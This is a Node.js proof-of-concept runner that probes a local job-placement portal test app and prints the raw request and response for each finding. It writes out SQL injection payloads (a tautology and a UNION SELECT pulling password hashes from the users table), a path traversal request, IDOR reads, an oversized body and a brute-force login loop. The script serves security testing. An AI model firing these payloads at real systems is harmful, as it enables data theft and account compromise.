'use strict';
// Proof-of-concept runner: prints the raw request/response for each security probe (local, dummy data only).
const fs = require('node:fs');
const path = require('node:path');
const { boot } = require('../tests/helpers');
const short = (s, n = 260) => (s.length > n ? s.slice(0, n) + ' ...[truncated]' : s);

(async () => {
  const t = await boot();
  const tpo = await t.login('tpo1'), s1 = await t.login('stud1'), s2 = await t.login('stud2');
  const off = await t.call('POST', '/api/offers', { token: tpo, body: { studentId: 1, jobId: 1 } });
  fs.writeFileSync(path.join(t.root, 'secret.txt'), 'TOP-SECRET-OUTSIDE-OFFER-DIR');
  const show = (label, req, r) => console.log(`\n### ${label}\n> ${req}\n< HTTP ${r.status}  ${short(r.text)}`);

  show('V1a student creates job', 'POST /api/jobs (as stud1)', await t.call('POST', '/api/jobs', { token: s1, body: { title: 'Fake Job', company: 'Evil Inc', minCgpa: 0, maxBacklogs: 9, branches: 'CSE' } }));
  show('V1b IDOR: stud2 reads stud1 eligibility', 'GET /api/students/1/jobs/1/eligibility (as stud2)', await t.call('GET', '/api/students/1/jobs/1/eligibility', { token: s2 }));
  show('V3a own eligibility response', 'GET /api/students/1/jobs/1/eligibility (as stud1)', await t.call('GET', '/api/students/1/jobs/1/eligibility', { token: s1 }));
  show('V3b search response', 'GET /api/students/search?branch=ECE (as tpo1)', await t.call('GET', '/api/students/search?branch=ECE', { token: tpo }));
  console.log(`\n(offer issued to student 1 -> filename returned: ${off.json && off.json.filename})`);
  show('V4a stud2 downloads stud1 offer by guessing name', 'GET /api/offers/files/offer_1_1.txt (as stud2)', await t.call('GET', '/api/offers/files/offer_1_1.txt', { token: s2 }));
  show('V4b path traversal', 'GET /api/offers/files/..%2Fsecret.txt (as stud1)', await t.call('GET', '/api/offers/files/..%2Fsecret.txt', { token: s1 }));
  show('V5a SQLi tautology', "GET /api/students/search?branch=' OR '1'='1 (as tpo1)", await t.call('GET', '/api/students/search?branch=' + encodeURIComponent("' OR '1'='1"), { token: tpo }));
  show('V5b SQLi UNION (users table)', "GET /api/students/search?branch=x' UNION SELECT ... FROM users-- (as tpo1)", await t.call('GET', '/api/students/search?branch=' + encodeURIComponent("x' UNION SELECT id, username, password_hash, role, NULL, NULL, NULL, NULL, 0, NULL FROM users--"), { token: tpo }));
  show('O1 malformed input', "GET /api/students/search?branch=' (as tpo1)", await t.call('GET', '/api/students/search?branch=' + encodeURIComponent("'"), { token: tpo }));
  const h = await t.call('GET', '/api/jobs', { token: s1 });
  console.log('\n### O2 response headers on GET /api/jobs\n< ' + [...h.headers.entries()].map(([k, v]) => `${k}: ${v}`).join(' | '));
  show('O3 oversized body (300 KB)', 'POST /api/jobs raw 300KB (as tpo1)', await t.call('POST', '/api/jobs', { token: tpo, raw: JSON.stringify({ title: 'x'.repeat(300 * 1024) }) }));
  const codes = [];
  for (let i = 0; i < 10; i++) codes.push((await t.call('POST', '/api/auth/login', { body: { username: 'stud3', password: 'bad' + i } })).status);
  console.log('\n### O4 10 consecutive wrong passwords for stud3\n< statuses: ' + codes.join(','));
  t.close();
})();
